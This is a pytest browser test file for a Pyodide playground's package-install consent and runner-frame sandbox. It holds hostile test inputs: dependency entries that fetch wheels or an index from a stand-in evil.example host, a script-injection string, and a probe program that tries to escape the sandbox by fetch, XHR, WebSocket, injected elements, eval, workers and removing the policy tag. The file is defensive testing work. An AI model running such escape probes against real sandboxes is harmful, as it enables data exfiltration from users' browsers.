"""The playground's package installs and its sandbox, in Chromium and Firefox, on the built site.

The claims worth a browser are about requests and origins, which no unit test sees: a link
that declares packages fetches nothing until the reader agrees; a refused entry fetches
nothing at all, from PyPI or from the host it names; the runner opened as a page of its own
runs nothing; and the frame's sandbox is exactly the one the page's comments promise.

Marked slow and browser: it builds the site and boots Pyodide several times per engine, and
the install scenario downloads a package from PyPI.
"""

from __future__ import annotations

import os
import re
import shutil
import subprocess
from collections.abc import Generator
from pathlib import Path
from typing import Any, Final

import pytest
from tests.browser_engines import endpoint, engines

from playground_runner import share
from textual_wasm import node
from textual_wasm.bundler import background_server

pytestmark = [pytest.mark.slow, pytest.mark.browser]

ROOT: Final[Path] = Path(__file__).resolve().parent.parent
PLAYGROUND: Final[Path] = ROOT / "playground"
HARNESS_DIR: Final[Path] = Path(__file__).parent / "harness"

SANDBOX: Final[str] = "allow-scripts allow-popups allow-downloads"
"""The runner frame's tokens, exactly: never `allow-same-origin`."""

PYPI_HOSTS: Final[frozenset[str]] = frozenset({"pypi.org", "files.pythonhosted.org"})

APP: Final[str] = """
from textual.app import App
from textual.widgets import Static


class Shown(App[None]):
    def compose(self):
        yield Static({text})
"""


def _program(dependencies: list[str], text: str, *, prelude: str = "") -> str:
    block = ""
    if dependencies:
        listed = ", ".join(f"'{entry}'" for entry in dependencies)
        block = f"# /// script\n# dependencies = [{listed}]\n# ///\n"
    return block + prelude + APP.format(text=text)


LINKS: Final[dict[str, dict[str, str]]] = {
    "install": {
        "fragment": share.encode(
            _program(
                ["humanize==4.12.3"],
                '"HUMANIZE " + humanize.intcomma(1234567)',
                prelude="import humanize\n",
            )
        ),
        "expect": "HUMANIZE 1,234,567",
    },
    "plain": {
        "fragment": share.encode(_program([], '"NO PACKAGES"')),
        "expect": "NO PACKAGES",
    },
    "url": {
        "fragment": share.encode(
            _program(
                ["humanize", "x @ https://evil.example/x-1.0-py3-none-any.whl"],
                '"SHOULD NOT RUN"',
            )
        ),
        "expect": "names a URL",
    },
    "index": {
        "fragment": share.encode(
            _program(["--index-url https://evil.example/simple humanize"], '"SHOULD NOT RUN"')
        ),
        "expect": "could not be installed",
    },
    "unknown": {
        "fragment": share.encode(_program(["textual-wasm-no-such-package==1.0"], '"X"')),
        "expect": "textual-wasm-no-such-package",
    },
    "markup": {
        "fragment": share.encode(_program(["[bold]x[/bold]<script>alert(1)</script>"], '"X"')),
        "expect": "could not be installed",
    },
}

ESCAPE: Final[str] = """
import asyncio
import json

import js
import micropip
from pyodide.ffi import create_proxy, to_js
from pyodide.http import pyfetch
from textual.app import App
from textual.widgets import Static

OTHER = "{other}"
violations = []


def record(event):
    violations.append(event.effectiveDirective)


js.addEventListener("securitypolicyviolation", create_proxy(record))


def element(tag, **attributes):
    node = js.document.createElement(tag)
    for name, value in attributes.items():
        node.setAttribute(name, value)
    js.document.head.append(node)


def send_xhr(url):
    request = js.XMLHttpRequest.new()
    request.open("GET", url)
    request.send()


async def remove_policy_then_fetch():
    for meta in js.document.querySelectorAll("meta[http-equiv]"):
        meta.remove()
    await js.fetch(OTHER + "after-removal.txt")


ATTEMPTS = {{
    "fetch": lambda: js.fetch(OTHER + "x.txt"),
    "pyfetch": lambda: pyfetch(OTHER + "py.txt"),
    "xhr": lambda: send_xhr(OTHER + "xhr.txt"),
    "websocket": lambda: js.WebSocket.new(OTHER.replace("http", "ws") + "ws"),
    "script": lambda: element("script", src=OTHER + "x.js"),
    "style": lambda: element("link", rel="stylesheet", href=OTHER + "x.css"),
    "img": lambda: element("img", src=OTHER + "x.svg"),
    "iframe": lambda: element("iframe", src=OTHER + "page.html"),
    "eval": lambda: js.eval("1 + 1"),
    "blob worker": lambda: js.Worker.new(
        js.URL.createObjectURL(js.Blob.new(to_js(["postMessage(1)"])))
    ),
    "micropip url": lambda: micropip.install(OTHER + "other-1.0-py3-none-any.whl"),
    "policy removed": remove_policy_then_fetch,
}}


class Escape(App[None]):
    def compose(self):
        yield Static("PROBING", id="out")

    async def on_mount(self) -> None:
        refused = []
        for name, attempt in ATTEMPTS.items():
            try:
                outcome = attempt()
                if hasattr(outcome, "__await__"):
                    await outcome
            except Exception:
                refused.append(name)
        await asyncio.sleep(2)
        js.globalThis.escapeReport = json.dumps(
            {{"refused": refused, "violations": sorted(set(violations))}}
        )
        self.query_one("#out", Static).update("PROBED")
"""
"""A program that tries every way out of the runner frame it can reach from Python.

`{other}` is another origin that serves files to anyone; the harness records whether any
request reached it. `refused` is what raised in Python, `violations` what the policy
reported, which is the only record of attempts that fail silently (an element that never
loads)."""

NAVIGATE: Final[str] = """
import js
from textual.app import App
from textual.widgets import Static


class Away(App[None]):
    def compose(self):
        yield Static("LEAVING")

    def on_mount(self) -> None:
        js.location.href = "{other}page.html"
"""

TOP_LEVEL: Final[str] = share.encode(
    "import js\njs.document.title = 'RAN'\n" + APP.format(text='"RAN"')
)
"""Retitles the page if it runs at all, which is how running it top-level would show."""


@pytest.fixture(scope="module")
def site() -> Generator[str]:
    """The playground as it deploys, served, and the URL it is served at.

    Served first and built second, because the build names the origin it is served from in
    the runner's policy (WebKit needs it; see `textual_wasm.csp.policy`), and a port the
    server chose itself is the only one that cannot collide. The server reads files per
    request, so the build can replace the directory under it.
    """
    pnpm = shutil.which("pnpm")
    if pnpm is None:
        pytest.skip("pnpm is not installed")
    dist = PLAYGROUND / "dist"
    dist.mkdir(exist_ok=True)
    with background_server(dist) as url:
        subprocess.run(  # noqa: S603
            [pnpm, "--dir", str(PLAYGROUND), "build"],
            check=True,
            capture_output=True,
            env={**os.environ, "PLAYGROUND_ORIGIN": url.rstrip("/")},
        )
        yield url


@pytest.fixture(scope="module")
def other_site(tmp_path_factory: pytest.TempPathFactory) -> Path:
    """Files on another origin, for the escape attempts to reach for."""
    directory = tmp_path_factory.mktemp("other")
    for name in ("x.txt", "py.txt", "xhr.txt", "after-removal.txt", "x.js", "x.css", "x.svg"):
        (directory / name).write_text("reached\n", encoding="utf-8")
    (directory / "page.html").write_text(
        "<!doctype html><title>Other page</title><p>Not the playground.</p>", encoding="utf-8"
    )
    return directory


@pytest.fixture(scope="module", params=engines())
def observed(request: pytest.FixtureRequest, site: str, other_site: Path) -> dict[str, Any]:
    available = node.availability([node.PLAYWRIGHT_PACKAGE])
    if not available.available or available.node is None or available.resolve_from is None:
        pytest.skip(f"{available.reason} {node.BROWSER_HINT}")
    with background_server(other_site) as other:
        result = node.run_harness(
            "playground-packages.mjs",
            {
                "resolveFrom": str(available.resolve_from),
                "url": site,
                "engine": request.param,
                "endpoint": endpoint(),
                "links": LINKS,
                "topLevel": TOP_LEVEL,
                "other": other,
                "escape": share.encode(ESCAPE.format(other=other)),
                "navigate": share.encode(NAVIGATE.format(other=other)),
            },
            node=available.node,
            directory=HARNESS_DIR,
            timeout=1800,
        )
    assert result.ok, result.stderr
    return result.payload


def _screen(record: dict[str, Any]) -> str:
    return "\n".join(record["screen"])


def test_a_link_with_packages_asks_and_lists_them(observed: dict[str, Any]) -> None:
    record = observed["install"]
    assert record["asked"]
    assert record["listed"] == ["humanize==4.12.3"]
    assert record["pypiLinks"] == ["https://pypi.org/project/humanize/"]


def test_nothing_is_fetched_from_pypi_before_the_reader_agrees(observed: dict[str, Any]) -> None:
    """Not even the runner's own packages: the frame is not started until the click."""
    assert not PYPI_HOSTS & set(observed["install"]["beforeClick"])


def test_the_install_contacts_only_pypi_and_the_pyodide_cdn(observed: dict[str, Any]) -> None:
    hosts = set(observed["install"]["hosts"])
    local = {host for host in hosts if host.startswith("127.0.0.1:")}
    assert hosts - local <= PYPI_HOSTS | {"cdn.jsdelivr.net"}


def test_after_agreeing_the_package_is_installed_and_imported(observed: dict[str, Any]) -> None:
    assert "HUMANIZE 1,234,567" in _screen(observed["install"])


def test_a_link_without_packages_runs_without_asking(observed: dict[str, Any]) -> None:
    record = observed["plain"]
    assert not record["asked"]
    assert "NO PACKAGES" in _screen(record)


@pytest.mark.parametrize("scenario", ["url", "index"])
def test_a_refused_entry_fetches_nothing(observed: dict[str, Any], scenario: str) -> None:
    """Nothing for any entry of the program, the valid `humanize` beside the bad one
    included. The runner's own boot still installs Textual from PyPI, so PyPI is
    contacted; what must not appear is a request for something the link named."""
    record = observed[scenario]
    assert "could not be installed" in _screen(record)
    assert "SHOULD NOT RUN" not in _screen(record)
    assert "evil.example" not in record["hosts"]
    assert [url for url in record["urls"] if "humanize" in url] == []


def test_names_from_a_link_are_shown_as_text(observed: dict[str, Any]) -> None:
    record = observed["markup"]
    assert record["listed"] == ["[bold]x[/bold]<script>alert(1)</script>"]
    assert record["scriptElements"] == 0
    assert "[bold]x[/bold]" in _screen(record)


def test_the_runner_frame_has_exactly_the_promised_sandbox(observed: dict[str, Any]) -> None:
    for name in LINKS:
        assert observed[name]["sandbox"] == SANDBOX


def test_the_runner_opened_on_its_own_runs_nothing(observed: dict[str, Any]) -> None:
    record = observed["topLevel"]
    assert "Open this program in the playground" in _screen(record)
    assert record["title"] != "RAN"


def test_the_panel_pins_a_package_into_the_program(observed: dict[str, Any]) -> None:
    record = observed["added"]
    (entry,) = record["listed"]
    assert re.fullmatch(r"humanize==\d+(\.\d+)+", entry)
    assert record["editor"].startswith(f'# /// script\n# dependencies = [ "{entry}" ]\n# ///')


def test_a_program_typed_here_runs_without_asking(observed: dict[str, Any]) -> None:
    assert not observed["added"]["asked"]


def test_a_package_that_does_not_exist_fails_naming_it(observed: dict[str, Any]) -> None:
    screen = _screen(observed["unknown"])
    assert "could not be installed" in screen
    assert "textual-wasm-no-such-package" in screen


def test_a_link_saved_as_the_draft_still_asks(observed: dict[str, Any]) -> None:
    record = observed["draft"]
    assert record["asked"]
    assert not PYPI_HOSTS & set(record["hosts"])


# --- the runner frame's own policy --------------------------------------------------------

ESCAPE_ATTEMPTS: Final[tuple[str, ...]] = (
    "fetch",
    "pyfetch",
    "eval",
    "micropip url",
    "policy removed",
)
"""The attempts that raise in Python, in both engines, when the policy blocks them.

Not the WebSocket (Chromium constructs it and fails it later) or the blob worker (both
engines construct it and fail it later), measured 2026-12-06: those show up as `connect-src`
and `worker-src` violations instead."""


def test_nothing_from_the_runner_reaches_another_origin(observed: dict[str, Any]) -> None:
    """The whole point: an app, and any package it installs, cannot send to or load from a
    host the policy does not name, by any of the routes Python reaches."""
    record = observed["escape"]
    assert record["report"] is not None, record["screen"]
    assert record["otherResponses"] == []


def test_each_escape_attempt_is_refused(observed: dict[str, Any]) -> None:
    refused = set(observed["escape"]["report"]["refused"])
    assert set(ESCAPE_ATTEMPTS) <= refused


def test_the_policy_reports_each_kind_of_blocked_load(observed: dict[str, Any]) -> None:
    """Elements that never load raise nothing; the violations are their record."""
    violations = set(observed["escape"]["report"]["violations"])
    for directive in ("connect-src", "img-src", "frame-src", "worker-src"):
        assert directive in violations
    assert any(name.startswith("script-src") for name in violations)
    assert any(name.startswith("style-src") for name in violations)


def test_a_runner_cannot_leave_another_page_in_its_place(observed: dict[str, Any]) -> None:
    """The runner's policy cannot stop its frame loading another page. Firefox blocks it
    with the playground page's `frame-src`; where that does not apply (Chromium), the
    playground notices the second load and takes the frame down. Either way the other page
    is not left inside the playground, where it could pose as the app."""
    record = observed["navigate"]
    other = observed["other"]
    assert record["blocked"] or "left the runner" in record["status"]
    assert [url for url in record["frameUrls"] if url.startswith(other)] == []


def test_a_normal_run_raises_no_violation(observed: dict[str, Any]) -> None:
    """Measured, not assumed: the policy allows everything a run with a package install
    needs."""
    assert observed["install"]["violations"] == []
